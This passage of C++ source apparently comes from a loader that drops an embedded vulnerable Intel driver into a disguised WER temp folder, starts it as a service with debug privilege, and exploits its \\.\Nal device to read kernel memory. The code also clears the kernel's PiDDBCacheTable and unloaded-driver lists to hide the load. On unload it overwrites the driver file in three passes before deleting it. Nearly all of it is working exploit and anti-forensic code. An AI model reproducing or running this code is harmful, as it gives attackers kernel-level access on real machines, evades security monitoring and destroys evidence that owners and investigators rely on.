                CloseHandle(hDevice);
                hDevice = nullptr;
                g_attachedExisting = false;
                return STATUS_DEVICE_BUSY;
            }

            kdmLog(L"[+] Attached to existing \\\\.\\Nal device (driver already loaded)");
            return STATUS_SUCCESS;
        }
        kdmLog(L"[!] \\Device\\Nal is present but could not be opened");
        return STATUS_ALREADY_REGISTERED;
    }

    kdmLog(L"[<] Loading vulnerable driver, Name: " << GetDriverNameW());

    std::wstring driver_path = GetDriverPath();
    if (driver_path.empty()) { kdmLog(L"[-] Can't find TEMP folder"); return STATUS_UNSUCCESSFUL; }

    std::wstring deepDir = driver_path.substr(0, driver_path.find_last_of(L'\\'));
    wchar_t randSubdir[24]{};
    for (int i = 0; i < 12; i++) randSubdir[i] = (wchar_t)(L'a' + (rand() % 26));
    deepDir += L"\\Microsoft\\Windows\\WER\\Temp\\LNC_";
    deepDir += randSubdir;
    std::error_code ec;
    std::filesystem::create_directories(deepDir, ec);

    std::wstring final_path = deepDir + L"\\" + GetDriverNameW() + L".sys";
    cachedFinalPath = final_path;
    _wremove(final_path.c_str());

    kdmLog(L"[*] Step 2/10: Writing driver to disk: " << final_path);

    if (!kdmUtils::CreateFileFromMemory(final_path,
            reinterpret_cast<const char*>(intel_driver_resource::driver),
            sizeof(intel_driver_resource::driver))) {
        kdmLog(L"[-] Failed to create vulnerable driver file");
        return STATUS_DISK_OPERATION_FAILED;
    }

    if (!AcquireDebugPrivilege()) {
        kdmLog(L"[-] Failed to acquire SeDebugPrivilege");
        _wremove(final_path.c_str());
        return STATUS_ACCESS_DENIED;
    }

    const NTSTATUS status = service::RegisterAndStart(final_path, GetDriverNameW());
    if (!NT_SUCCESS(status)) {
        kdmLog(L"[-] Failed to register and start service for the vulnerable driver");
        _wremove(final_path.c_str());
        return status;
    }

    hDevice = CreateFileW(L"\\\\.\\Nal", GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                          OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (!hDevice || hDevice == INVALID_HANDLE_VALUE) {
        kdmLog(L"[-] Failed to open \\\\.\\Nal - vulnerable driver did not start");
        Unload();
        return STATUS_NOT_FOUND;
    }

    ntoskrnlAddr = kdmUtils::GetKernelModuleAddress("ntoskrnl.exe");
    if (!ntoskrnlAddr) {
        kdmLog(L"[-] Failed to get ntoskrnl.exe");
        Unload();
        return STATUS_BAD_DLL_ENTRYPOINT;
    }

    IMAGE_DOS_HEADER dosHeader{};
    if (!ReadMemory(ntoskrnlAddr, &dosHeader, sizeof(dosHeader)) ||
        dosHeader.e_magic != IMAGE_DOS_SIGNATURE) {
        kdmLog(L"[-] Can't exploit vulnerable driver (Nal read failed)");
        Unload();
        return STATUS_INVALID_IMAGE_FORMAT;
    }

    if (!ClearPiDDBCacheTable())
        kdmLog(L"[!] ClearPiDDBCacheTable failed (continuing)");
    if (!ClearMmUnloadedDrivers())
        kdmLog(L"[!] ClearMmUnloadedDrivers failed (continuing)");

    kdmLog(L"[+] Vulnerable driver loaded and ready");
    return STATUS_SUCCESS;
}

bool Unload() {
    if (g_attachedExisting) {
        CloseHandle(hDevice);
        hDevice = nullptr;
        g_attachedExisting = false;
        kdmLog(L"[+] Attached-driver mode - closing handle only");
        return true;
    }

    if (hDevice) { CloseHandle(hDevice); hDevice = nullptr; }

    NTSTATUS stopStatus = service::StopAndRemove(GetDriverNameW());
    if (!NT_SUCCESS(stopStatus))
        kdmLog(L"[!] service::StopAndRemove failed - wiping file anyway");

    std::wstring driver_path = GetFinalDriverPath();
    HANDLE hFile = CreateFileW(driver_path.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING,
                               FILE_FLAG_WRITE_THROUGH | FILE_FLAG_NO_BUFFERING, nullptr);
    if (hFile == INVALID_HANDLE_VALUE)
        hFile = CreateFileW(driver_path.c_str(), GENERIC_WRITE, 0, nullptr, OPEN_EXISTING,
                            FILE_FLAG_WRITE_THROUGH, nullptr);

    if (hFile != INVALID_HANDLE_VALUE) {
        LARGE_INTEGER fileSize{};
        if (GetFileSizeEx(hFile, &fileSize)) {
            SIZE_T overwriteLen = (SIZE_T)fileSize.QuadPart + 4096;
            overwriteLen = (overwriteLen + 511) & ~511ull;
            void* randomData = VirtualAlloc(nullptr, overwriteLen, MEM_COMMIT, PAGE_READWRITE);
            if (randomData) {
                DWORD written = 0;
                for (size_t i = 0; i < overwriteLen; i++) ((BYTE*)randomData)[i] = (BYTE)(rand() % 256);
                SetFilePointer(hFile, 0, nullptr, FILE_BEGIN);
                WriteFile(hFile, randomData, (DWORD)overwriteLen, &written, nullptr);
                FlushFileBuffers(hFile);

                memset(randomData, 0, overwriteLen);
                SetFilePointer(hFile, 0, nullptr, FILE_BEGIN);
                WriteFile(hFile, randomData, (DWORD)overwriteLen, &written, nullptr);
                FlushFileBuffers(hFile);

                for (size_t i = 0; i < overwriteLen; i++) ((BYTE*)randomData)[i] = (BYTE)(rand() % 256);
                SetFilePointer(hFile, 0, nullptr, FILE_BEGIN);
                WriteFile(hFile, randomData, (DWORD)overwriteLen, &written, nullptr);
                FlushFileBuffers(hFile);

                VirtualFree(randomData, 0, MEM_RELEASE);
            }
        }
        CloseHandle(hFile);
        kdmLog(L"[+] Vul driver overwritten (3-pass) before unlink");
    }

    std::wstring tempName = driver_path + L".tmp";
    MoveFileW(driver_path.c_str(), tempName.c_str());
    if (!DeleteFileW(tempName.c_str())) _wremove(tempName.c_str());

    cachedFinalPath.clear();
    return NT_SUCCESS(stopStatus);
}

}
